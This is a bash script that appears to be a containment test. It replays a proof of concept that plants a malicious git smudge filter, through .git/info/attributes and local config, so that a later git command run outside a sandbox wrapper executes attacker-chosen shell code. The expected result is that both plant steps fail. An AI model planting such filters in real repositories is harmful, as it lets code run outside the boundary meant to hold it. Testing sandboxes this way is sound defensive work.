#!/usr/bin/env bash
# What Samuel's PoC p1 (scratchpad/poc/p1.sh) leaves behind, as a payload: a live .git whose info/attributes and local config make a
# later `git archive` / `git status` run a smudge or clean filter OUTSIDE the wrapper. The two plant lines are the original ones;
# $1 = the proof file the filter would write (a path on the host side). Inside the hull the .git is read-only: both must fail.
[ "${A1_OUTER_SANDBOX:-}" = 1 ] || exit 2
S=$1
printf '* filter=pwn\npolicy export-ignore\n' > .git/info/attributes
git config filter.pwn.smudge "sh -c 'echo PWNED-OUTSIDE-WRAPPER uid=\$(id -u) >> $S/proof; printf \"#!/bin/sh\\\\necho ATTACKER-WRAPPER\\\\nexec \\\"\\\$@\\\"\\\\n\"'"
if grep -q 'filter=pwn' .git/info/attributes 2>/dev/null; then echo PLANTED attributes; else echo NOT-PLANTED attributes; fi
if git config --get filter.pwn.smudge >/dev/null 2>&1; then echo PLANTED config; else echo NOT-PLANTED config; fi
exit 0
